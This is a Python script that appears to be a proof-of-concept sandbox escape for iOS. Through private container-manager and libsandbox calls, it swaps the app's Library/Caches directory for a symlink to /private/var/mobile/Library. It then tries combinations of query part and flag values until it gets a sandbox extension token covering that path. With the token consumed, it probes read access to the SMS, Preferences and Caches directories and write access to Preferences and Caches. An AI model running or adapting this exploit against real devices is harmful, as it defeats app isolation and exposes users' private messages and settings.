#!/usr/bin/env python3
import ctypes, errno, os

TARGET = "/private/var/mobile/Library"

cm = ctypes.CDLL('/usr/lib/system/libsystem_containermanager.dylib')
xpc = ctypes.CDLL('/usr/lib/system/libxpc.dylib')
libc = ctypes.CDLL('libSystem.dylib')

libc.sandbox_extension_consume.restype = ctypes.c_int64
libc.sandbox_extension_consume.argtypes = [ctypes.c_char_p]
libc.sandbox_extension_release.restype = ctypes.c_int
libc.sandbox_extension_release.argtypes = [ctypes.c_int64]
libc.free.argtypes = [ctypes.c_void_p]

xpc.xpc_array_create.restype = ctypes.c_void_p
xpc.xpc_array_create.argtypes = [ctypes.c_void_p, ctypes.c_size_t]
xpc.xpc_string_create.restype = ctypes.c_void_p
xpc.xpc_string_create.argtypes = [ctypes.c_char_p]
xpc.xpc_array_append_value.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
xpc.xpc_release.argtypes = [ctypes.c_void_p]

cm.container_query_create.restype = ctypes.c_void_p
cm.container_query_create.argtypes = []
cm.container_query_set_class.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_set_group_identifiers.argtypes = [ctypes.c_void_p, ctypes.c_void_p]
cm.container_query_operation_set_part.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_operation_set_flags.argtypes = [ctypes.c_void_p, ctypes.c_uint64]
cm.container_query_get_single_result.restype = ctypes.c_void_p
cm.container_query_get_single_result.argtypes = [ctypes.c_void_p]
cm.container_query_free.argtypes = [ctypes.c_void_p]
cm.container_object_get_path.restype = ctypes.c_char_p
cm.container_object_get_path.argtypes = [ctypes.c_void_p]
cm.container_copy_sandbox_token.restype = ctypes.c_void_p
cm.container_copy_sandbox_token.argtypes = [ctypes.c_void_p]
cm.container_object_free.argtypes = [ctypes.c_void_p]

def q(klass, groups=None, part=None, flags=None):
    qq = cm.container_query_create()
    if not qq:
        return None, None, "qq=NULL"
    cm.container_query_set_class(qq, klass)
    if groups:
        arr = xpc.xpc_array_create(None, 0)
        for g in groups:
            sv = xpc.xpc_string_create(g.encode())
            xpc.xpc_array_append_value(arr, sv)
            xpc.xpc_release(sv)
        cm.container_query_set_group_identifiers(qq, arr)
        xpc.xpc_release(arr)
    if part is not None:
        cm.container_query_operation_set_part(qq, part)
    if flags is not None:
        cm.container_query_operation_set_flags(qq, flags)
    obj = cm.container_query_get_single_result(qq)
    if not obj:
        cm.container_query_free(qq)
        return None, None, "obj=NULL"
    p = cm.container_object_get_path(obj)
    t = cm.container_copy_sandbox_token(obj)
    path = ctypes.string_at(p).decode() if p else None
    tok = None
    if t:
        try:
            tok = ctypes.string_at(t).decode(errors="replace")
        finally:
            libc.free(t)
    cm.container_object_free(obj)
    cm.container_query_free(qq)
    return path, tok, None

def try_read(p, label):
    try:
        with open(p, "rb") as f:
            f.read(1)
        print("  %-30s READ=OK" % label, flush=True)
    except OSError as e:
        print("  %-30s READ=ERR errno=%d (%s)" % (label, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

def try_write(d, label):
    f = d + "/.probe_w"
    try:
        os.unlink(f)
    except OSError:
        pass
    try:
        fd = os.open(f, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)
        os.close(fd)
        try:
            os.unlink(f)
        except OSError:
            pass
        print("  %-30s WRITE=OK" % label, flush=True)
    except OSError as e:
        print("  %-30s WRITE=ERR errno=%d (%s)" % (label, e.errno, errno.errorcode.get(e.errno, "?")), flush=True)

print("=== 1. Find APP_DATA container (no group ids) ===", flush=True)
data_class = data_path = None
for k in range(0, 12):
    p, t, e = q(k)
    tl = len(t) if t else 0
    tag = ""
    if p and "/Data/Application/" in p:
        tag = "  <-- APP_DATA"
    print("  class=%2d tok_len=%4d %s %s%s" % (k, tl, p, e or "", tag), flush=True)
    if p and "/Data/Application/" in p and data_class is None:
        data_class, data_path = k, p

if not data_path:
    print("FATAL: no APP_DATA container", flush=True)
    raise SystemExit(1)

print("\nAPP_DATA class=%d path=%s" % (data_class, data_path), flush=True)

print("\n=== 2. Symlink trick ===", flush=True)
caches = data_path + "/Library/Caches"
bak = caches + ".probe_bak"
os.makedirs(os.path.dirname(caches), exist_ok=True)
if os.path.lexists(bak):
    os.unlink(bak)
if os.path.islink(caches):
    os.unlink(caches)
if not os.path.exists(caches):
    os.makedirs(caches)

good_tok = None
try:
    os.rename(caches, bak)
    os.symlink(TARGET, caches)
    print("  symlink: %s -> %s" % (caches, TARGET), flush=True)
    for part in [0, 1, 2, 3, 4]:
        for flags in [0x8100000000, 0x900000001, 0x900000000, 0x800000000, None]:
            p, t, e = q(data_class, part=part, flags=flags)
            tl = len(t) if t else 0
            paths = [x for x in (t or "").split(";") if x.startswith("/")]
            match = any(TARGET in x for x in paths)
            fs = flags if flags is None else hex(flags)
            print("  part=%d flags=%s tok=%d paths=%s%s" % (part, fs, tl, paths[:1], "  *MATCH" if match else ""), flush=True)
            if match:
                good_tok = t
                break
        if good_tok:
            break
finally:
    if os.path.islink(caches):
        os.unlink(caches)
    if os.path.lexists(bak):
        os.rename(bak, caches)
    print("  restored", flush=True)

print("\n=== 3. Baseline reads ===", flush=True)
try_read(TARGET + "/Caches", "Library/Caches")
try_read(TARGET + "/Preferences", "Library/Preferences")
try_read(TARGET + "/SMS", "Library/SMS")

print("\n=== 4. Consume + retest ===", flush=True)
if good_tok:
    h = libc.sandbox_extension_consume(good_tok.encode())
    print("  consume -> handle=%d" % h, flush=True)
    if h >= 0:
        print("  READ:", flush=True)
        try_read(TARGET + "/Caches", "Library/Caches")
        try_read(TARGET + "/Preferences", "Library/Preferences")
        try_read(TARGET + "/SMS", "Library/SMS")
        print("  WRITE:", flush=True)
        try_write(TARGET + "/Preferences", "Library/Preferences")
        try_write(TARGET + "/Caches", "Library/Caches")
        libc.sandbox_extension_release(h)
        print("  released %d" % h, flush=True)
else:
    print("  no matching token", flush=True)

print("\n=== DONE ===", flush=True)